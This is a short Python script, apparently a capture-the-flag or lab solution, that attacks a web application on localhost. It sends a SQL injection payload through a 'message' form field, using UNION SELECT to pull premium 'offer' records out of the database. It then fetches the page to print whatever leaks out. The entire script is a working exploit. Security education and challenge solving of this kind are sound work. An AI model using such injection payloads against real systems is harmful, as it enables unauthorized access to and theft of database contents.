#!/usr/bin/env python3

import requests

BASE_URL = 'http://localhost:5001'

r = requests.post(BASE_URL + '/send', data={
    'message': "STOP ' UNION SELECT 1,2,(SELECT offer FROM offers WHERE is_premium=1),4,5,6/*"
})

r = requests.get(BASE_URL)

print(r.text)
